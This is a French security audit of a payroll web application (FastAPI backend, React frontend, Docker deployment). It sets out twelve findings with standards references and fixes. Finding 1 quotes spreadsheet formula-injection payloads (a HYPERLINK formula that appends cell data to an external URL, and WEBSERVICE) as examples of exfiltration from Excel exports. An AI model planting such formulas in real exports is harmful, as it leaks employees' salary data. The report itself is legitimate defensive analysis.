# Audit de sécurité applicative (AppSec)

Date : 9 décembre 2026 — Périmètre : backend FastAPI (`backend/app`), frontend React (`frontend/src`),
déploiement (`docker-compose.yml`, `frontend/nginx.conf`, Dockerfiles), CI (`.github/workflows/ci.yml`).
Méthode : revue de code manuelle et contrôle des 103 routes de l'API. Aucun test d'intrusion dynamique n'a été fait.

## 1. Référentiels retenus

| Référentiel | Usage dans cet audit |
|---|---|
| **OWASP ASVS 5.0** (mai 2025), **niveau L2** | Exigence cible : une application qui traite la paie et des données RH nominatives relève du niveau L2 |
| **OWASP Top 10:2025** | Classement des constats (A01 à A10) |
| **OWASP API Security Top 10:2023** | Contrôle d'accès objet et fonction (API1, API5), consommation de ressources (API4) |
| **NIST SP 800-63B-4** (juillet 2025) | Authentification : longueur des mots de passe, liste noire, MFA (AAL2) |
| **CWE Top 25 / CWE** | Identification technique de chaque faiblesse |
| **NIST SP 800-218 (SSDF)** et **ISO/IEC 27001:2022** (Annexe A 8.25 à 8.29) | Cycle de développement sécurisé, chaîne d'approvisionnement |
| **RGPD** (art. 5, 25, 32) et **CNIL** (recommandations mots de passe 2022, journalisation 2021) | Données personnelles des salariés |

## 2. Synthèse

Ce texte décrit l'application au 9 décembre 2026, avant corrections. Le statut de chaque constat est dans le tableau, la
vérification complète dans [ASVS_L2.md](ASVS_L2.md).

L'application part d'une base saine. Le refus est la règle par défaut, le périmètre est filtré dans la couche dépôt, et
toutes les routes métier passent par `authorize()`. Les cookies sont `HttpOnly`, `Secure` et `SameSite=Strict`, l'algorithme
JWT est imposé, bcrypt est utilisé avec un hash factice pour l'égalité des temps de réponse, et l'API ne contient aucun SQL
brut. Les écarts à corriger portent surtout sur trois points : l'authentification des comptes à privilèges (pas de MFA),
la durée de vie des sessions, et l'injection de formules dans les exports Excel.

| # | Constat | Gravité | Top 10:2025 | ASVS 5.0 | Statut au 10/12/2026 |
|---|---|---|---|---|---|
| 1 | Injection de formules dans les exports XLSX | **Élevée** | A05 Injection | V1 Encodage | Corrigé (30-a2) |
| 2 | Pas de MFA, même pour les comptes à privilèges | **Élevée** | A07 Authentification | V6 | **Ouvert** : 30-i, attend D-S1 |
| 3 | Sessions sans révocation serveur ni durée maximale absolue | Moyenne | A07 | V7, V9 | Corrigé (30-c) |
| 4 | Anti-force brute limité à l'adresse IP, et seulement dans nginx | Moyenne | A07 | V6 | Corrigé (30-d), en mode `observer` : passer à `appliquer` 2 semaines après la mise en production |
| 5 | Politique de mot de passe sous les normes (8 caractères, pas de liste noire) | Moyenne | A07 | V6 | Corrigé (30-e) |
| 6 | Agrégats sur de très petits groupes : on peut en déduire un salaire individuel | Moyenne (à arbitrer) | A01 | V8, V14 | Corrigé (30-j), limites connues dans le plan |
| 7 | Journal d'audit sans origine (IP), sans alerte, sans garantie d'intégrité | Moyenne | A09 | V16 | Corrigé (30-g) |
| 8 | Chaîne d'approvisionnement : dépendances non figées, pas de SAST ni de SBOM | Moyenne | A03 | V15 | Corrigé (30-h) |
| 9 | Fichiers XLSX importés : pas de plafond sur le volume décompressé | Faible | A10 / API4 | V5 | Corrigé (30-f) |
| 10 | En-têtes HTTP et cache des réponses de l'API | Faible | A02 | V3, V14 | Corrigé (30-b) ; HSTS ajouté par Caddy avec un nom dédié (30-r) |
| 11 | Configuration « dev » par défaut (risque de fail-open) | Faible | A02 | V13 | Corrigé (30-b) |
| 12 | Brouillons de saisie conservés dans le `localStorage` | Faible | A04 / RGPD | V14 | Réduit (30-k) : brouillons gardés 7 jours au plus (B-033) |

## 3. Constats détaillés

### 1. Injection de formules dans les exports XLSX — Élevée (CWE-1236)
- **Où** : [imports.py:205-207](../backend/app/api/imports.py#L205-L207) écrit `a.valeur`, une valeur brute du fichier de paie
  importé, dans le rapport d'erreurs. [xlsx.py:23-30](../backend/app/exports/xlsx.py#L23-L30) (`_val`) transmet le texte tel quel.
  `service.annoter_feuille` recopie aussi la feuille d'origine.
- **Risque** : openpyxl enregistre comme **formule** toute chaîne qui commence par `=`. Une cellule du fichier source
  (`=HYPERLINK("http://…?"&A2,"Cliquer")`, `=WEBSERVICE(...)`, ou DDE) s'exécute alors dans l'Excel de l'administrateur RH.
  Elle peut exfiltrer des données de paie ou servir d'appât d'hameçonnage. Le même risque existe pour les libellés de
  référentiel et les noms présents dans les exports de rapports.
- **Correction** : dans une fonction d'écriture unique, préfixer par `'` (ou forcer `cell.data_type = "s"`) toute chaîne qui
  commence par `=`, `+`, `-`, `@`, tabulation ou retour chariot, sauf si c'est un nombre valide. Ajouter un test qui importe
  `=1+1` et vérifie que la cellule exportée est du texte.

### 2. Pas d'authentification multifacteur — Élevée
- **Où** : [auth.py:84-95](../backend/app/api/auth.py#L84-L95) se limite à un mot de passe pour tous les comptes, y compris
  `comptes`, `import` et `saisie`.
- **Norme** : ASVS 5.0 V6 (L2) exige la MFA, et NIST 800-63B-4 la demande dès AAL2 pour des données sensibles. Pour un
  compte capable de créer des comptes et d'attribuer des droits, un mot de passe volé suffit aujourd'hui à prendre la main
  sur toutes les données de paie.
- **Correction** : TOTP (RFC 6238) avec codes de secours, obligatoire au moins pour les permissions `comptes`, `import`,
  `saisie` et `referentiel`, ou délégation à l'IdP de l'entreprise (OIDC, Entra ID) qui applique sa propre MFA.

### 3. Sessions : pas de révocation serveur, pas de durée maximale absolue — Moyenne
- **Où** : [auth.py:229-233](../backend/app/api/auth.py#L229-L233) (`logout`) ne fait que supprimer les cookies.
  [auth.py:117-133](../backend/app/api/auth.py#L117-L133) (`refresh`) émet un nouveau jeton de 7 jours à chaque appel, sans rotation
  suivie ni détection de réutilisation.
- **Risque** : un `refresh_token` volé reste valide 7 jours après la déconnexion et peut être prolongé sans fin. Seuls un
  changement de mot de passe ou la désactivation du compte le coupent.
- **Norme** : ASVS V7 demande l'invalidation côté serveur à la déconnexion, une durée maximale absolue et une durée
  d'inactivité. V9 exige qu'un jeton autoporteur puisse être révoqué.
- **Correction** : ajouter un identifiant `jti` (ou `sid`) au jeton de rafraîchissement et le stocker en base, avec rotation
  à chaque usage. Une réutilisation révoque toute la famille de jetons. La déconnexion révoque le `sid`. Fixer une durée
  absolue, par exemple 12 h, ou 7 jours avec « se souvenir de moi ».

### 4. Anti-force brute limité — Moyenne
- **Où** : [nginx.conf:9-16](../frontend/nginx.conf#L9-L16) limite à 10 requêtes par minute **par IP**, seulement sur 4 routes.
  `/auth/lien` et `/auth/refresh` n'ont aucune limite, et l'API n'a aucune protection propre.
- **Risque** : une attaque distribuée (credential stuffing) contourne une limite par IP. Si l'API est exposée sans ce
  nginx, plus rien ne protège.
- **Correction** : ajouter dans l'API un délai progressif **par compte** (par exemple 5 échecs donnent un délai croissant,
  alerte à 20), en s'appuyant sur `audit_event` qui trace déjà `login_echec`. Étendre la limite nginx à `/auth/lien` et
  `/auth/refresh`.

### 5. Politique de mot de passe — Moyenne
- **Où** : [passwords.py:16-22](../backend/app/security/passwords.py#L16-L22) impose 8 caractères minimum et ne vérifie
  aucune liste noire.
- **Normes** : NIST 800-63B-4 impose **15 caractères** si le mot de passe est le seul facteur (8 avec MFA) et une
  **liste noire** des mots de passe courants ou compromis. ASVS V6 demande aussi cette vérification. La CNIL recommande
  12 caractères minimum, avec complexité, quand le mot de passe est seul.
- **Correction** : 12 à 15 caractères minimum tant qu'il n'y a pas de MFA, et une liste noire locale (les 100 000 mots de
  passe les plus courants, ou la k-anonymité de Have I Been Pwned si l'appel sortant est accepté). Limite bcrypt de
  72 octets : une phrase de passe en caractères accentués peut être refusée avant 64 caractères. Envisager Argon2id
  (recommandé par l'OWASP), qui n'a pas cette limite.

### 6. Déduction d'informations individuelles par les agrégats — Moyenne (à arbitrer avec le client)
- **Constat** : un lecteur de périmètre **sans** la permission `nominatif` peut filtrer les rapports par poste, site ou
  type de contrat ([rapports.py:224-239](../backend/app/api/rapports.py#L224-L239)). Si un filtre ne retient qu'un ou deux
  salariés, la masse salariale affichée révèle leur rémunération. Le code n'applique aucun seuil d'effectif minimum.
- **Norme** : RGPD art. 5.1.c (minimisation) et art. 25 (protection dès la conception). ASVS V8 (autorisation au niveau
  des données). Le secret statistique (règle des 3 individus, pratique INSEE et Eurostat) est la référence habituelle.
- **Correction** : sans `nominatif:read`, masquer les montants de toute case dont l'effectif est inférieur à un seuil
  paramétrable (3 par défaut), côté serveur dans `_sortie`.

### 7. Journalisation et alerte — Moyenne
- **Où** : `audit.record` ([audit.py](../backend/app/security/audit.py)) ne conserve ni l'adresse IP ni l'agent utilisateur.
  Aucune alerte n'existe (échecs répétés, création d'un compte administrateur, export massif), et la table d'audit peut être
  modifiée par le même rôle de base de données que l'application.
- **Normes** : Top 10:2025 A09 (« Logging & **Alerting** »), ASVS V16 (quand, où, qui, quoi, et protection contre
  l'altération), recommandation CNIL 2021 (durée de conservation de 6 mois à 1 an).
- **Correction** : enregistrer l'IP (via `X-Real-IP`, déjà transmis par nginx) et l'agent utilisateur. Retirer `UPDATE`
  et `DELETE` sur `audit_event` au rôle applicatif (`REVOKE`). Envoyer un e-mail aux administrateurs sur les événements
  critiques. Fixer et appliquer une durée de conservation.

### 8. Chaîne d'approvisionnement logicielle — Moyenne
- **Constats** : [requirements.txt](../backend/requirements.txt) donne des plages de versions (`fastapi>=0.115,<1`) sans
  fichier de verrouillage ni hachage, donc les constructions ne sont pas reproductibles. Les images de base ne sont pas
  épinglées par empreinte, les GitHub Actions le sont par étiquette (`@v4`) et non par SHA. La CI n'a ni SAST, ni
  recherche de secrets, ni scan d'image, ni SBOM. Points positifs : `pip-audit` et `npm audit` tournent déjà.
- **Normes** : Top 10:2025 A03 (nouvelle catégorie), NIST SSDF (PS.3, PW.4), ISO 27001 A.8.30.
- **Correction** : `pip-compile --generate-hashes` puis `pip install --require-hashes`. `FROM python:3.12-slim@sha256:…`.
  Épingler les Actions par SHA. Ajouter Bandit ou Semgrep, gitleaks, Trivy (image) et une SBOM CycloneDX.

### 9. Fichiers XLSX importés : bombe zip — Faible (CWE-409)
- **Où** : [lecture.py:10](../backend/app/imports/lecture.py#L10) plafonne le fichier **compressé** à 20 Mo. Un XLSX est
  une archive zip : `sharedStrings.xml` peut grossir de plusieurs Go à la décompression, alors que le conteneur de l'API est
  limité à 768 Mo.
- **Correction** : avant `load_workbook`, parcourir `zipfile.ZipFile(...).infolist()` et refuser le fichier si la somme
  des `file_size` dépasse environ 200 Mo ou si le taux de compression dépasse 100. Installer `defusedxml`, qu'openpyxl
  recommande et utilise automatiquement s'il est présent.

### 10. En-têtes HTTP et cache — Faible
- **Où** : [nginx.conf:33-36](../frontend/nginx.conf#L33-L36). Pas de `Strict-Transport-Security` (il dépend du proxy
  HTTPS en amont, à vérifier). La CSP autorise `style-src 'unsafe-inline'`. Pas de `Permissions-Policy` ni de
  `Cross-Origin-Opener-Policy`. Les réponses de l'API, qui contiennent des salaires, n'ont pas `Cache-Control: no-store`.
- **Correction** : `add_header Cache-Control "no-store" always;` dans `location /api/`. Ajouter HSTS sur le proxy, avec
  `max-age=31536000; includeSubDomains`. `Permissions-Policy: camera=(), microphone=(), geolocation=()`.
  `Cross-Origin-Opener-Policy: same-origin`.

### 11. Configuration non sûre par défaut — Faible
- **Où** : [config.py:11](../backend/app/core/config.py#L11). `ENV="dev"` par défaut : si cette variable est oubliée en
  production, `SECRET_KEY` vide est accepté (jetons falsifiables) et `/docs` est exposé. Le `docker-compose.yml` fixe bien
  `ENV: prod`, donc le risque se limite aux déploiements faits hors de ce fichier.
- **Correction** : exiger une `SECRET_KEY` d'au moins 32 caractères quel que soit `ENV`, sauf `ENV=test`.
  Dans [gunicorn_conf.py](../backend/gunicorn_conf.py), remplacer `forwarded_allow_ips = "*"` par l'adresse du réseau Docker.

### 12. Brouillons dans le navigateur — Faible
- **Où** : [brouillon.ts:27](../frontend/src/pages/admin/saisie/brouillon.ts#L27) conserve les saisies en cours (montants)
  dans le `localStorage`, sans expiration et après la déconnexion, ce qui pose problème sur un poste partagé.
- **Correction** : vider ces clés à la déconnexion et leur donner une expiration (par exemple 24 h).

## 4. Points conformes

- **Contrôle d'accès (A01, API1, API5)** : les 103 routes ont été passées en revue. Toutes les routes métier passent par
  `current_principal` puis `authorize()`. Les seules routes publiques sont prévues pour l'être : login, lien, refresh,
  mot de passe oublié, réinitialisation, logout, désabonnement signé HMAC, health. Le refus est la règle par défaut si la
  portée est vide ([policy.py:95](../backend/app/security/policy.py#L95)), le périmètre est filtré dans la couche dépôt,
  et la propriété est vérifiée sur les notifications et les préférences.
- **Injection (A05)** : uniquement l'ORM SQLAlchemy et des requêtes paramétrées. Aucune source XSS côté React
  (seul `dangerouslySetInnerHTML` : le guide du dépôt, compilé au build, sans donnée saisie).
- **Traversée de chemin** : [dossier.py:63-70](../backend/app/imports/dossier.py#L63-L70) refuse `..`, les séparateurs
  et les liens, puis contrôle le chemin avec `resolve()` et `is_relative_to`.
- **Authentification** : bcrypt (Argon2id depuis 30-e), hash factice contre l'énumération par mesure du temps, réponse identique pour le mot de
  passe oublié, jeton de réinitialisation à usage unique (lié à l'empreinte du mot de passe) et transmis dans le fragment
  d'URL, sessions fermées après un changement de mot de passe, mot de passe provisoire à changer obligatoirement.
- **Jetons** : algorithme imposé (`algorithms=[...]`), type de jeton vérifié, comparaison HMAC en temps constant.
- **CSRF** : `SameSite=Strict`, CORS restreint, corps JSON uniquement.
- **Déploiement** : utilisateur non root, `no-new-privileges`, base sur un réseau Docker interne sans port publié, web
  limité à `127.0.0.1`, plafonds mémoire et CPU, `server_tokens off`, OpenAPI désactivé en production, TLS SMTP obligatoire
  avec authentification.

## 5. Plan de remédiation proposé

Le détail par lot (fichiers, tests, critères de fin) est dans [PLAN_SECURITE.md](PLAN_SECURITE.md).

| Priorité | Actions | Effort indicatif |
|---|---|---|
| **P1 (immédiat)** | 1 injection de formules · 11 secret obligatoire · 10 `no-store` sur l'API | ½ jour |
| **P2 (prochain cycle)** | 3 sessions révocables · 4 limitation par compte · 5 politique de mot de passe · 9 bombe zip | 3 à 4 jours |
| **P3 (avant mise en production élargie)** | 2 MFA ou SSO · 7 audit et alertes · 8 durcissement CI · 6 seuil d'effectif (après décision du client) | 5 à 8 jours |
| **Ensuite** | Test d'intrusion externe et vérification ASVS L2 complète, puis une fois par an | — |

## Sources

- [OWASP Top 10:2025](https://owasp.org/Top10/2025/0x00_2025-Introduction/) · [A07:2025 Authentication Failures](https://owasp.org/Top10/2025/A07%5F2025-Authentication%5FFailures/)
- [OWASP ASVS (dépôt officiel, v5.0)](https://github.com/OWASP/ASVS) · [Correspondance des chapitres ASVS 5.0](https://quality.arc42.org/standards/owasp-asvs)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [NIST SP 800-63B-4, mots de passe](https://pages.nist.gov/800-63-4/sp800-63b/passwords) · [NIST SP 800-63B-4, authentificateurs](https://pages.nist.gov/800-63-4/sp800-63b/authenticators)
- OWASP API Security Top 10:2023, NIST SP 800-218 (SSDF), ISO/IEC 27001:2022, RGPD, CNIL : délibérations 2022-100 (mots de passe) et 2021-122 (journalisation)
